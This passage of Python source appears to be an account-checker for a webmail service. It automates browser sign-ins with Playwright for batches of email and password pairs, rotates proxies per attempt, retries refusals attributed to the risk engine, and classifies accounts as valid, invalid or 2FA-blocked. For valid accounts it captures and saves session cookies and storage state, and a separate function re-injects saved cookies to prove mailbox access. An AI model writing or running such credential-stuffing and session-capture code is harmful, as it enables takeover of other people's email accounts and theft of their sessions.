    # opened the mailbox is a guess, not an answer.
    if status in ("valid", "twofa", "nudge", "passkey", "unknown"):
        ok, why = _confirm_mailbox(page, t)
        if ok:
            if status == "valid":
                return "valid", detail + " / " + why
            return "valid", detail + " / " + why
        if status == "valid":
            return "twofa", "password accepted, mailbox blocked: " + why
        if status == "nudge":
            return "nudge", "password accepted, mailbox blocked: " + why
        if status == "passkey":
            return "twofa", "passkey page held, mailbox blocked: " + why
        return status, detail + " / mailbox: " + why

    return status, detail


def login(page, email, password, mode="block", trace=None, email_label="",
          attempts=ATTEMPTS):
    """Run the sign-in, retrying a rejection once. Returns (status, detail).

    A refusal on a web sign-in can come from a lost form POST or from the risk
    engine rather than from the password, so one refusal is not a verdict. The
    whole flow is re-run on a fresh page load, and only the second refusal
    returns `invalid`.
    """
    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    attempts = max(1, int(attempts or 1))
    status, detail = "error", ""
    for n in range(1, attempts + 1):
        if n > 1:
            t("STEP", "--- attempt %d/%d on a fresh load ---" % (n, attempts))
        status, detail = _login_once(page, email, password, mode, t)
        if status != "invalid":
            if n > 1:
                detail = "%s (attempt %d)" % (detail, n)
            return status, detail
        t("WARN", "attempt %d refused: %s" % (n, detail))
    return "invalid", "%s (confirmed on %d attempts)" % (detail, attempts)


# --------------------------------------------------------------------- public
def check_one(email, password, proxy=None, mode="block", out_dir=None,
              trace=None):
    row = {"email": email, "password": password, "status": "error",
           "detail": "", "cookies": [], "storage_state": None, "files": {}}
    if sync_playwright is None:
        row["detail"] = "playwright is not installed"
        return row
    conf = parse_proxy(proxy) if isinstance(proxy, str) else proxy
    try:
        with sync_playwright() as pw:
            browser = _launch(pw, conf)
            ctx = _context(browser, mode)
            try:
                page = ctx.new_page()
                status, detail = login(page, email, password, mode, trace)
                row["status"], row["detail"] = status, detail
                if status == "valid":
                    row["cookies"] = ctx.cookies()
                    try:
                        row["storage_state"] = ctx.storage_state()
                    except Exception:
                        row["storage_state"] = None
                    row["files"] = save_session(row["cookies"],
                                                row["storage_state"], email, out_dir)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        row["status"] = "error"
        row["detail"] = "%s: %s" % (type(exc).__name__, exc)
    return row


def run_batch(accounts, workers=2, proxies=None, mode="block", sticky=False,
              out_dir=None, progress=None, stop=None, trace=None,
              trace_path=None):
    """Many accounts. One browser per worker, one fresh context per account.

    `sticky` keeps one proxy per ACCOUNT; otherwise the proxy advances per
    attempt. `trace(level, msg)` gets every line, and `trace_path` mirrors them
    to a file.
    """
    accounts = [a for a in (accounts or []) if a and a[0]]
    if not accounts:
        return []

    def t(level, msg, who=""):
        line = "%s  [%-5s]  %s  %s" % (datetime_stamp(), level, who or "-", msg)
        append_trace(trace_path, line)
        if callable(trace):
            try:
                trace(level, msg, who, line)
            except Exception:
                pass

    if sync_playwright is None:
        for e, _p in accounts:
            t("BAD", "playwright is not installed", e)
        return [{"email": e, "password": p, "status": "error",
                 "detail": "playwright is not installed", "cookies": [],
                 "storage_state": None, "files": {}} for e, p in accounts]

    proxies = [p for p in (proxies or []) if p]
    workers = max(1, min(int(workers or 1), 6))
    total = len(accounts)
    results = [None] * total
    lock = threading.Lock()
    done = [0]

    t("STEP", "run start: %d account(s), %d worker(s), %d proxy line(s), mode=%s, "
              "sticky=%s" % (total, workers, len(proxies), mode, sticky))

    def _proxy_for(index):
        if not proxies:
            return None
        return proxies[index % len(proxies)] if sticky else proxies[
            (index * 7 + int(time.time())) % len(proxies)]

    def _work(lo, hi):
        if stop is not None and stop.is_set():
            return
        first = _proxy_for(lo)
        t("STEP", "worker up: accounts %d-%d, proxy %s"
          % (lo + 1, min(hi, total), first or "direct"))
        try:
            with sync_playwright() as pw:
                browser = _launch(pw, parse_proxy(first) if first else None)
                try:
                    for i in range(lo, min(hi, total)):
                        if stop is not None and stop.is_set():
                            t("WARN", "stop honoured before account %d" % (i + 1))
                            break
                        email, password = accounts[i]
                        row = {"email": email, "password": password,
                               "status": "error", "detail": "", "cookies": [],
                               "storage_state": None, "files": {}}
                        t("STEP", "--- account %d/%d ---" % (i + 1, total), email)
                        ctx = _context(browser, mode)
                        started = time.time()
                        try:
                            page = ctx.new_page()
                            status, detail = login(
                                page, email, password, mode,
                                lambda lv, m, w=email: t(lv, m, w), email)
                            row["status"], row["detail"] = status, detail
                            if status == "valid":
                                row["cookies"] = ctx.cookies()
                                try:
                                    row["storage_state"] = ctx.storage_state()
                                except Exception:
                                    row["storage_state"] = None
                                t("OK", "cookies captured: %d (%d key)"
                                  % (len(row["cookies"]),
                                     len(key_cookies(row["cookies"]))), email)
                                row["files"] = save_session(
                                    row["cookies"], row["storage_state"],
                                    email, out_dir)
                        except Exception as exc:
                            row["status"] = "error"
                            row["detail"] = "%s: %s" % (type(exc).__name__, exc)
                            t("BAD", "raised: %s" % row["detail"], email)
                        finally:
                            try:
                                ctx.close()
                            except Exception:
                                pass
                        t("STEP", "account %d done: %s in %.1fs"
                          % (i + 1, row["status"], time.time() - started), email)
                        with lock:
                            results[i] = row
                            done[0] += 1
                            n = done[0]
                        if callable(progress):
                            try:
                                progress(n, total, email, row["status"])
                            except Exception:
                                pass
                finally:
                    try:
                        browser.close()
                    except Exception:
                        pass
        except Exception as exc:
            t("BAD", "worker died: %s: %s" % (type(exc).__name__, exc))
            for i in range(lo, min(hi, total)):
                with lock:
                    if results[i] is None:
                        results[i] = {"email": accounts[i][0],
                                      "password": accounts[i][1],
                                      "status": "error", "cookies": [],
                                      "storage_state": None, "files": {},
                                      "detail": "worker died: %s: %s"
                                                % (type(exc).__name__, exc)}
                        done[0] += 1

    chunk = max(1, (total + workers - 1) // workers)
    threads = []
    for w in range(workers):
        lo = w * chunk
        if lo >= total:
            break
        th = threading.Thread(target=_work, args=(lo, lo + chunk), daemon=True)
        th.start()
        threads.append(th)
    for th in threads:
        th.join()
    t("STEP", "run end: %d result(s)" % len([r for r in results if r]))
    return [r for r in results if r]


def test_session(storage_state, mode="block", trace=None):
    """Re-inject a saved session and prove it. (ok, detail)."""
    if sync_playwright is None:
        return False, "playwright is not installed"
    cookies = (storage_state or {}).get("cookies") or []
    if not cookies:
        return False, "that file carries no cookies"

    def t(level, msg):
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    t("STEP", "%d cookie(s) loaded" % len(cookies))
    try:
        with sync_playwright() as pw:
            browser = _launch(pw)
            ctx = _context(browser, mode)
            try:
                ctx.add_cookies(cookies)
                page = ctx.new_page()
                return _confirm_mailbox(page, t, 25)
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        return False, "%s: %s" % (type(exc).__name__, exc)


# ----------------------------------------------------------------- inspector
# Everything below is inert unless inspect_one() is running on THIS thread.
# The flow calls _probe() at each checkpoint; with no recorder set it returns
# immediately, so a normal run pays nothing.
_REC = threading.local()

_BUNDLE_README = """ms_web inspector bundle
=======================
summary.json      what ran, what it decided, every checkpoint, click result
notes.log         every trace line, timestamped
console.jsonl     console messages and page errors
network.jsonl     requests and responses, in order
elements_NN_*.html  DOM snapshot at that checkpoint
clickmap_NN_*.json  every visible control: index, text, CSS path, box
shot_NN_*.png     viewport screenshot with the click map drawn on it
sources.json      script / stylesheet / iframe inventory
resources.json    resource timings, storage keys, cookie names

Read a clickmap, pick an index, and replay it with the "Click after the run"
box - that is the button pin-point, headless.
"""

_JS_MAP = r"""
() => {
  const vis = (el) => {
    try {
      const r = el.getBoundingClientRect();
      if (r.width < 3 || r.height < 3) return false;
      const s = window.getComputedStyle(el);
      if (s.visibility === 'hidden' || s.display === 'none') return false;
      if (s.opacity === '0') return false;
      return r.bottom > 0 && r.top < window.innerHeight + 40;
    } catch (e) { return false; }
  };
  const esc = (v) => String(v).replace(/"/g, '\\"');
  const sel = (el) => {
    if (el.id && /^[A-Za-z][\w:.\-]*$/.test(el.id)) return '#' + el.id;
    const dt = el.getAttribute('data-testid');
    if (dt) return '[data-testid="' + esc(dt) + '"]';
    const nm = el.getAttribute('name');
    if (nm) return el.tagName.toLowerCase() + '[name="' + esc(nm) + '"]';
    const al = el.getAttribute('aria-label');
    if (al) return el.tagName.toLowerCase() + '[aria-label="' + esc(al) + '"]';
    let path = [], cur = el, depth = 0;
    while (cur && cur.nodeType === 1 && depth < 6) {
      let part = cur.tagName.toLowerCase();
      const p = cur.parentElement;
      if (p) {
        const same = Array.prototype.filter.call(p.children,
          (c) => c.tagName === cur.tagName);
        if (same.length > 1) part += ':nth-of-type(' + (same.indexOf(cur) + 1) + ')';
      }
      path.unshift(part);
      cur = p;
      depth += 1;
    }
    return path.join(' > ');
  };
  const nodes = document.querySelectorAll(
    'button, a[href], input, select, textarea, [role="button"], [role="link"],' +
    ' [role="checkbox"], summary, label');
  const out = [];
  let i = 0;
  for (const el of nodes) {
    if (!vis(el)) continue;
    const r = el.getBoundingClientRect();
    const text = (el.innerText || el.value || el.getAttribute('aria-label') ||
                  el.getAttribute('placeholder') || '').trim().slice(0, 90);
    out.push({i: i, tag: el.tagName.toLowerCase(), text: text,
              selector: sel(el), x: Math.round(r.left), y: Math.round(r.top),
              w: Math.round(r.width), h: Math.round(r.height),
              enabled: !el.disabled, role: el.getAttribute('role') || ''});
    i += 1;
    if (i >= 300) break;
  }
  return out;
}
"""

_JS_OVERLAY_ADD = r"""
(rows) => {
  const old = document.getElementById('__insp_overlay');
  if (old) old.remove();
  const host = document.createElement('div');
  host.id = '__insp_overlay';
  host.style.cssText =
    'position:fixed;left:0;top:0;width:100%;height:100%;pointer-events:none;' +
    'z-index:2147483647';
  for (const b of rows) {
    const d = document.createElement('div');
    d.style.cssText = 'position:absolute;left:' + b.x + 'px;top:' + b.y +
      'px;width:' + b.w + 'px;height:' + b.h +
      'px;border:2px solid #ff2d55;background:rgba(255,45,85,.12)';
    const t = document.createElement('span');
    t.textContent = b.i;
    t.style.cssText =
      'position:absolute;left:0;top:-16px;background:#ff2d55;color:#fff;' +
      'font:11px/16px monospace;padding:0 4px;border-radius:3px';
    d.appendChild(t);
    host.appendChild(d);
  }
  document.body.appendChild(host);
}
"""

_JS_OVERLAY_DEL = r"""
() => { const h = document.getElementById('__insp_overlay'); if (h) h.remove(); }
"""

_JS_SOURCES = r"""
() => ({
  origin: location.origin,
  title: document.title,
  scripts: Array.prototype.slice.call(document.scripts).map((s) => ({
    src: s.src || '', inline: !s.src, chars: (s.text || '').length })).slice(0, 200),
  styles: Array.prototype.slice.call(
    document.querySelectorAll('link[rel=stylesheet]')).map((l) => l.href).slice(0, 100),
  frames: Array.prototype.slice.call(
    document.querySelectorAll('iframe')).map((f) => f.src).slice(0, 50)
})
"""

_JS_RESOURCES = r"""
() => {
  const rows = performance.getEntriesByType('resource').map((e) => ({
    name: e.name, type: e.initiatorType, ms: Math.round(e.duration),
    size: e.transferSize }));
  const keys = (s) => { try { return Object.keys(s).slice(0, 200); }
                        catch (e) { return []; } };
  let cookieNames = [];
  try {
    cookieNames = document.cookie.split(';').map((c) => c.trim().split('=')[0])
      .filter(Boolean).slice(0, 200);
  } catch (e) {}
  return { resources: rows.slice(0, 500), localStorage: keys(localStorage),
           sessionStorage: keys(sessionStorage), cookieNames: cookieNames,
           origin: location.origin };
}
"""


class _Recorder:
    """One account's inspector capture. Every method is defensive."""

    MAX_CONSOLE = 2000
    MAX_NET = 3000
    MAX_NOTES = 6000
    MAX_HTML = 500000

    def __init__(self, folder, email):
        self.folder = folder
        self.email = email
        self.seq = 0
        self.shots = 0
        self.max_shots = 10
        self.console = []
        self.network = []
        self.notes = []
        self.checkpoints = []
        self.maps = {}
        self.sources = None
        self.resources = None
        self.click_result = ""
        self.lock = threading.Lock()
        try:
            os.makedirs(folder, exist_ok=True)
        except Exception:
            pass

    def _stamp(self):
        self.seq += 1
        return "%02d" % self.seq

    def note(self, kind, text):
        with self.lock:
            if len(self.notes) < self.MAX_NOTES:
                self.notes.append("%s  [%s]  %s"
                                  % (datetime_stamp(), kind, text))

    def _on_console(self, msg):
        try:
            loc = msg.location if isinstance(msg.location, dict) else {}
            with self.lock:
                if len(self.console) >= self.MAX_CONSOLE:
                    return
                self.console.append({"t": datetime_stamp(), "type": msg.type,
                                     "text": msg.text,
                                     "url": loc.get("url", "")})
        except Exception:
            pass

    def _on_request(self, req):
        try:
            with self.lock:
                if len(self.network) >= self.MAX_NET:
                    return
                self.network.append({"t": datetime_stamp(), "kind": "request",
                                     "method": req.method, "url": req.url,
                                     "type": req.resource_type})
        except Exception:
            pass

    def _on_response(self, resp):
        try:
            with self.lock:
                if len(self.network) >= self.MAX_NET:
                    return
                self.network.append({"t": datetime_stamp(), "kind": "response",
                                     "status": resp.status, "url": resp.url})
        except Exception:
            pass

    def _on_failed(self, req):
        try:
            self.note("requestfailed", "%s %s" % (req.method, req.url))
        except Exception:
            pass

    def _on_nav(self, frame):
        try:
            if frame == frame.page.main_frame:
                self.note("nav", frame.url)
        except Exception:
            pass

    def attach(self, page):
        try:
            page.on("console", self._on_console)
            page.on("pageerror", lambda e: self.note("pageerror", str(e)))
            page.on("request", self._on_request)
            page.on("response", self._on_response)
            page.on("requestfailed", self._on_failed)
            page.on("framenavigated", self._on_nav)
        except Exception as exc:
            self.note("warn", "attach failed: %s" % exc)

    def _eval(self, page, js):
        try:
            return page.evaluate(js)
        except Exception as exc:
            self.note("warn", "eval failed: %s" % exc)
            return None

    def click_map(self, page):
        rows = self._eval(page, _JS_MAP)
        return rows if isinstance(rows, list) else []

    def shot(self, page, tag, rows):
        try:
            page.evaluate(_JS_OVERLAY_ADD, rows)
        except Exception:
            pass
        path = os.path.join(self.folder, "shot_%s.png" % tag)
        try:
            page.screenshot(path=path)
            self.shots += 1
        except Exception as exc:
            self.note("warn", "screenshot failed: %s" % exc)
        finally:
            try:
                page.evaluate(_JS_OVERLAY_DEL)
            except Exception:
                pass

    def checkpoint(self, page, label, shot=True):
        tag = "%s_%s" % (self._stamp(), _slug(label)[:40])
        url = ""
        try:
            url = page.url
        except Exception:
            pass
        self.checkpoints.append({"tag": tag, "label": label, "url": url})
        self.note("checkpoint", "%s %s" % (label, url))
        html = ""
        try:
            html = page.evaluate("() => document.documentElement.outerHTML") or ""
        except Exception:
            pass
        if html:
            try:
                with open(os.path.join(self.folder, "elements_%s.html" % tag),
                          "w", encoding="utf-8", errors="ignore") as fh:
                    fh.write(html[:self.MAX_HTML])
            except Exception:
                pass
        rows = self.click_map(page)
        self.maps[tag] = rows
        try:
            with open(os.path.join(self.folder, "clickmap_%s.json" % tag),
                      "w", encoding="utf-8") as fh:
                json.dump(rows, fh, indent=1)
        except Exception:
            pass
        if self.sources is None:
            self.sources = self._eval(page, _JS_SOURCES)
            self.resources = self._eval(page, _JS_RESOURCES)
        if shot and self.shots < self.max_shots:
            self.shot(page, tag, rows)

    def click(self, page, target, t):
        """Click a map index or a selector. (ok, detail)."""
        target = (target or "").strip()
        if not target:
            return False, "no target"
        sel = target
        if target.isdigit():
            last = list(self.maps.values())[-1] if self.maps else []
            idx = int(target)
            hit = next((r for r in last if r.get("i") == idx), None)
            if hit is None:
                return False, "index %d is not in the last click map" % idx
            sel = hit.get("selector") or ""
            if not sel:
                return False, "that map row carries no selector"
        self.note("click", sel)
        try:
            page.locator(sel).first.click(timeout=8000)
        except Exception as exc:
            return False, "click failed on %s: %s" % (sel, type(exc).__name__)
        return True, "clicked %s" % sel

    def write_all(self, status, detail):
        def dump(name, obj):
            try:
                with open(os.path.join(self.folder, name), "w",
                          encoding="utf-8") as fh:
                    json.dump(obj, fh, indent=1)
            except Exception:
                pass

        with self.lock:
            con = list(self.console)
            net = list(self.network)
            notes = list(self.notes)
        try:
            with open(os.path.join(self.folder, "console.jsonl"), "w",
                      encoding="utf-8") as fh:
                for row in con:
                    fh.write(json.dumps(row) + "\n")
        except Exception:
            pass
        try:
            with open(os.path.join(self.folder, "network.jsonl"), "w",
                      encoding="utf-8") as fh:
                for row in net:
                    fh.write(json.dumps(row) + "\n")
        except Exception:
            pass
        try:
            with open(os.path.join(self.folder, "notes.log"), "w",
                      encoding="utf-8") as fh:
                fh.write("\n".join(notes) + "\n")
        except Exception:
            pass
        dump("sources.json", self.sources or {})
        dump("resources.json", self.resources or {})
        dump("summary.json", {"email": self.email, "status": status,
                              "detail": detail, "shots": self.shots,
                              "checkpoints": self.checkpoints,
                              "click_result": self.click_result,
                              "console": len(con), "network": len(net)})
        try:
            with open(os.path.join(self.folder, "README.txt"), "w",
                      encoding="utf-8") as fh:
                fh.write(_BUNDLE_README)
        except Exception:
            pass


def _probe(page, label, shot=True):
    """Checkpoint on the recorder for THIS thread, if one is running."""
    rec = getattr(_REC, "rec", None)
    if rec is None or page is None:
        return
    try:
        rec.checkpoint(page, label, shot=shot)
    except Exception:
        pass


def inspect_one(email, password, proxy=None, mode="block", out_dir=None,
                trace=None, click="", max_shots=10):
    """One account with the full inspector bundle. Returns a result dict.

    `click` is a click-map index or a selector, replayed AFTER the run and
    re-captured. Never raises; a failure lands in `error`.
    """
    row = {"email": email, "status": "error", "detail": "", "dir": out_dir or "",
           "error": "", "shots": 0, "console": 0, "network": 0, "clicked": ""}
    if sync_playwright is None:
        row["error"] = row["detail"] = "playwright is not installed"
        return row
    if not out_dir:
        row["error"] = row["detail"] = "no output folder was given"
        return row

    rec = _Recorder(out_dir, email)
    try:
        rec.max_shots = max(2, min(int(max_shots or 10), 24))
    except Exception:
        rec.max_shots = 10

    def t(level, msg):
        rec.note(level, msg)
        if callable(trace):
            try:
                trace(level, msg)
            except Exception:
                pass

    _REC.rec = rec
    conf = parse_proxy(proxy) if isinstance(proxy, str) else proxy
    try:
        with sync_playwright() as pw:
            browser = _launch(pw, conf)
            ctx = _context(browser, mode)
            try:
                page = ctx.new_page()
                rec.attach(page)
                status, detail = login(page, email, password, mode, t)
                row["status"], row["detail"] = status, detail
                if click:
                    ok, why = rec.click(page, click, t)
                    row["clicked"] = why
                    t("STEP", "click %r -> %s" % (click, why))
                    if ok:
                        time.sleep(2.5)
                        _probe(page, "after-click", shot=True)
                        ok2, why2 = _confirm_mailbox(page, t)
                        t("STEP", "mailbox after the click: %s (%s)" % (ok2, why2))
                        row["clicked"] += " | mailbox after: %s" % why2
                if status == "valid":
                    row["cookies"] = ctx.cookies()
            finally:
                try:
                    ctx.close()
                except Exception:
                    pass
                try:
                    browser.close()
                except Exception:
                    pass
    except Exception as exc:
        row["error"] = row["detail"] = "%s: %s" % (type(exc).__name__, exc)
    finally:
        _REC.rec = None
        rec.click_result = row["clicked"]
        try:
            rec.write_all(row["status"], row["detail"])
        except Exception:
            pass
        row["shots"] = rec.shots
        row["console"] = len(rec.console)
        row["network"] = len(rec.network)
    return row


def zip_bundle(folder, limit_mb=40):
    """Every file in a bundle folder as one zip. (bytes, note)."""
    if not folder or not os.path.isdir(folder):
        return b"", "no bundle folder"
    buf = io.BytesIO()
    total = 0
    budget = float(limit_mb) * 1024.0 * 1024.0
    try:
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for name in sorted(os.listdir(folder)):
                path = os.path.join(folder, name)
                if not os.path.isfile(path):
                    continue
                size = os.path.getsize(path)
                if total + size > budget:
                    continue
                total += size
                zf.write(path, name)
    except Exception as exc:
        return b"", "%s: %s" % (type(exc).__name__, exc)
    return buf.getvalue(), "%d bytes" % total
